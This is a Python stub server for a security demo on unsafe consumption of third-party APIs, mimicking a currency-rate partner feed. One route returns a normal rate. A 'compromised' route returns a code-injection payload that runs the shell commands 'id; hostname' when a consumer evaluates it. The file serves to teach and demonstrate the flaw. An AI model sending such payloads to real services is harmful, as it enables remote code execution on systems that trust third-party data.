"""Stub 'FX partner' feed for the A10 demo (unsafe consumption of third-party APIs).

/rate              -> what the legitimate partner normally returns
/compromised-rate  -> what an attacker returns after compromising (or spoofing) the partner
"""
from http.server import BaseHTTPRequestHandler, HTTPServer

RESPONSES = {
    "/rate": b"1.27",
    "/compromised-rate": b"__import__('os').popen('id; hostname').read()",
}


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        body = RESPONSES.get(self.path)
        self.send_response(200 if body else 404)
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(body or b"not found")


if __name__ == "__main__":
    HTTPServer(("0.0.0.0", 9000), Handler).serve_forever()
